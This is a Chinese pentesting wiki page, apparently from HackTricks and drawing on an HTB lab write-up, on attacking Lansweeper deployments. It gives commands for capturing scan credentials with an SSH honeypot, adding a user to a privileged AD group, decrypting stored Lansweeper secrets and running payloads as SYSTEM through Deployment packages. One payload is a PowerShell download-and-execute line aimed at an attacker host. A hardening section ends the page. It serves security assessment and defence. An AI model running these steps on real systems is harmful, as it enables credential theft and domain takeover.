# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Lansweeper 滥用：凭据窃取、机密解密与部署 RCE

{{#include ../../banners/hacktricks-training.md}}

Lansweeper 是一个 IT 资产发现与清点平台，通常部署在 Windows 上，并与 Active Directory 集成。Lansweeper 中配置的凭据由其扫描引擎用于通过 SSH、SMB/WMI 和 WinRM 等协议对资产进行身份验证。配置错误往往会导致：

- 通过将扫描目标重定向到攻击者控制的主机（蜜罐）来截获凭据
- 滥用 Lansweeper 相关组所暴露的 AD ACL，以获取远程访问权限
- 在主机上解密 Lansweeper 配置的机密（连接字符串和已存储的扫描凭据）
- 通过 Deployment 功能在受管终端上执行代码（通常以 SYSTEM 身份运行）

本页概述了在安全评估中滥用这些行为的实用攻击流程和命令。

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) 通过蜜罐窃取扫描凭据（SSH 示例）

思路：创建一个指向你主机的扫描目标，并将现有扫描凭据映射到该目标。扫描运行时，Lansweeper 会尝试使用这些凭据进行身份验证，你的蜜罐即可捕获它们。<sup>[[1]](#references)</sup>

步骤概览（Web 界面）：
- 扫描 → 扫描目标 → 添加扫描目标
  - 类型：IP 范围（或单个 IP）= 你的 VPN IP
  - 将 SSH 端口配置为可访问的端口（例如，如果 22 端口被阻止，则使用 2022）
  - 禁用计划任务，并计划手动触发扫描
- 扫描 → 扫描凭据 → 确保存在 Linux/SSH 凭据；将其映射到新目标（按需启用全部凭据）
- 在目标上点击“立即扫描”
- 运行 SSH 蜜罐并获取尝试使用的用户名/密码

使用 sshesame 的示例：<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

针对 DC 服务验证捕获到的凭据：

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

备注
- 其他协议的情况并不相同：SMB/WinRM 监听器通常获取的是 NTLM 挑战—响应，而非明文密码。破解或中继该响应取决于协商使用的协议保护措施；请参见[网络投毒与中继攻击](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)。SSH 密码身份验证通常是最简单的明文凭据场景。
- SSH 公钥身份验证会向服务器暴露用户名和公钥指纹，**但不会**暴露私钥或其密码短语。应从被攻陷的 Lansweeper 服务器中恢复基于密钥的凭据，而不要指望蜜罐泄露这些信息。<sup>[[2]](#references)</sup>
- 许多扫描器会通过独特的客户端标识字符串表明自身身份（例如 RebexSSH），并会尝试执行无害命令（uname、whoami 等）。

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>凭据选择顺序很重要

重新扫描时，Lansweeper 会先重试上次对该资产验证成功的凭据，然后按配置顺序尝试显式映射的凭据，最后尝试相同类型的全局凭据。因此，能够接受首次密码身份验证的蜜罐通常不会观察到后续的回退凭据；在获得授权的凭据路径评估期间， 如果目标是验证完整的回退序列，请记录并拒绝这些尝试。<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) 滥用 AD ACL：将自己添加到应用管理员组以获得远程访问权限

使用 BloodHound 枚举已被攻陷账户的有效权限。常见的发现是，某个扫描器专用或应用专用组（例如“Lansweeper Discovery”）对某个特权组（例如“Lansweeper Admins”）拥有 GenericAll 权限。如果该特权组也是“Remote Management Users”的成员，那么将自己添加进去后即可使用 WinRM。<sup>[[1]](#references)[[5]](#references)</sup>

收集示例：

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

在 Linux 上使用 BloodyAD 利用组上的 GenericAll 权限：<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

然后获取交互式 shell：

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

提示：Kerberos 操作对时间很敏感。如果遇到 KRB_AP_ERR_SKEW，请先与 DC 同步时间：

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) 解密主机上由 Lansweeper 配置的机密信息

在 Lansweeper 服务器上，ASP.NET 站点通常会存储一个加密的连接字符串，以及应用程序使用的对称密钥。获得适当的本地访问权限后，你可以解密数据库连接字符串，然后提取已存储的扫描凭据。<sup>[[1]](#references)</sup>

常见位置：
- Web 配置文件：`C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- 应用程序密钥：`C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

使用 SharpLansweeperDecrypt 自动解密并导出已存储的凭据。不带参数运行时，当前可执行文件会解密 `web.config`、连接数据库并导出所有已配置的扫描凭据；如果已有加密值和密钥文件，`-e` 也支持离线或手动解密：<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

预期输出包括数据库连接详情和明文扫描凭据，例如在整个环境中使用的 Windows 和 Linux 账户。这些账户通常在域主机上拥有较高的本地权限：

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

使用恢复的 Windows 扫描凭据获取特权访问权限：

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Lansweeper 部署 → SYSTEM 远程代码执行

作为“Lansweeper Admins”的成员，Web 界面会显示“Deployment”和“Configuration”。在 Deployment → Deployment packages 下，你可以创建在目标资产上运行任意命令的程序包。Lansweeper 使用管理扫描凭据访问目标计算机的 Task Scheduler 和 `C$`，然后为部署创建任务。当程序包使用 **System Account** 运行模式时，有效负载会以 `NT AUTHORITY\SYSTEM` 身份执行；其他运行模式可以使用映射的扫描凭据或当前登录用户， 因此，请确认所选模式，不要想当然地认为会以 SYSTEM 身份运行。<sup>[[1]](#references)[[7]](#references)</sup>

主要步骤：
- 创建一个新的 Deployment 程序包，运行一条 PowerShell 或 cmd 命令（反向 Shell、添加用户等）。
- 指定目标资产（例如运行 Lansweeper 的域控制器/主机），然后单击 Deploy/Run now。
- 获取以 SYSTEM 身份运行的 Shell。

有效负载示例（PowerShell）：

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

操作安全（OPSEC）
- 部署操作会产生大量活动，并在 Lansweeper 和 Windows 事件日志中留下记录。请谨慎使用。

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>部署痕迹和第二个凭据暴露点

扫描器通过 `C$` 将部署可执行文件写入 `C:\Windows\LSDeployment`。程序包文件通常从 `DefaultPackageShare$` 读取，该共享对应于 `C:\Program Files (x86)\Lansweeper\PackageShare`，也可能从特定于 IP 范围的程序包共享读取。重要的是，Lansweeper 文档指出，程序包共享凭据以**可逆加密形式存储在每台接收部署的计算机的注册表中**。应将受感染的受管终端视为该共享账户可能泄露的位置；重建 Lansweeper 活动时，请检查部署目录、计划任务历史记录以及已配置的程序包共享。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>检测与加固

- 限制或禁用匿名 SMB 枚举。监控 RID 循环和对 Lansweeper 共享的异常访问。
- 出口流量控制：阻止或严格限制扫描器主机的出站 SSH/SMB/WinRM 流量。对非标准端口（例如 2022）和 Rebex 等异常客户端标识信息发出警报。
- 保护 `Website\\web.config` 和 `Key\\Encryption.txt`。将机密移至外部密钥库，并在泄露时轮换密钥。可考虑使用权限最小化的服务账户，并在可行时使用 gMSA。
- AD 监控：对 Lansweeper 相关组（例如 “Lansweeper Admins”、“Remote Management Users”）的更改，以及授予特权组 GenericAll/Write 成员资格的 ACL 更改发出警报。
- 审计 Deployment 程序包的创建、更改和执行，并将新的远程计划任务与写入 `C:\Windows\LSDeployment` 的操作关联起来；对启动 `cmd.exe`/`powershell.exe` 或建立意外出站连接的程序包发出警报。
- 程序包共享凭据只应拥有 **Read & Execute** 权限，且绝不可将其用于管理操作。条件允许时，优先采用基于代理的资产盘点：如果所有计算机都由代理扫描且未使用部署模块，Lansweeper 就不需要存储计算机扫描凭据。<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>相关主题
- [SMB/LSA/SAMR 枚举与 RID 循环](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Kerberos 身份验证与时钟偏差注意事项](kerberos-authentication.md)
- [BloodHound 路径分析](bloodhound.md)
- [WinRM 使用与横向移动](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>参考资料
- [1] [HTB：Sweep — 滥用 Lansweeper 扫描、AD ACL 和机密信息攻陷域控制器 (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame（SSH 蜜罐）](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [创建并映射扫描凭据 — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [部署要求 — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
